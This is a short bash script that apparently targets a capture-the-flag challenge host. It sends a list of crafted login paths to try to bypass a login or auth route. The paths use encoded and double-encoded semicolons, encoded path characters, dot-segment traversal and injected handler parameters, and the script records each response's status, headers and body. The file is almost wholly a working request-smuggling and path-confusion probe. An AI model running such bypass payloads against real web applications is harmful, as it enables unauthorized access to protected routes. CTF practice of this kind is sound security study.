#!/usr/bin/env bash
set -euo pipefail

base="${1:-http://chal3.teagod.tech:34148}"
out_dir="$(cd "$(dirname "$0")" && pwd)/encoded_login"
mkdir -p "$out_dir"

paths=(
  "/login%3Bname=auth%3Bhandler=component"
  "/login%253Bname=auth%253Bhandler=component"
  "/login/%2e%2e/login%3Bname=auth%3Bhandler=component"
  "/login%2fname=auth%3bhandler=component"
  "/%6c%6f%67%69%6e;name=auth;handler=component"
  "/%6c%6f%67%69%6e%3bname=auth%3bhandler=component"
  "/login?file=/assets/manual.css;name=auth;handler=component"
  "/login?component=/assets/manual.css;name=auth;handler=component"
  "/login?auth=/assets/manual.css;name=auth;handler=component"
  "/login?loader=/assets/manual.css;name=auth;handler=component"
)

{
  printf 'base=%s\n' "$base"
  i=0
  for p in "${paths[@]}"; do
    i=$((i + 1))
    body="$out_dir/$(printf '%02d' "$i").body"
    headers="$out_dir/$(printf '%02d' "$i").headers"
    : > "$body"; : > "$headers"
    code="$(curl -sS -m 10 --path-as-is -D "$headers" -o "$body" -w '%{http_code}' "$base$p" || true)"
    printf '\n%s code=%s bytes=%s\n' "$p" "$code" "$(wc -c < "$body" | tr -d ' ')"
    awk 'BEGIN{IGNORECASE=1}/^(HTTP|Set-Cookie|Location|Content-Type|Content-Length)/{print}' "$headers"
    LC_ALL=C tr '\n' ' ' < "$body" | head -c 900
    printf '\n'
  done
} | tee "$out_dir/summary.txt"
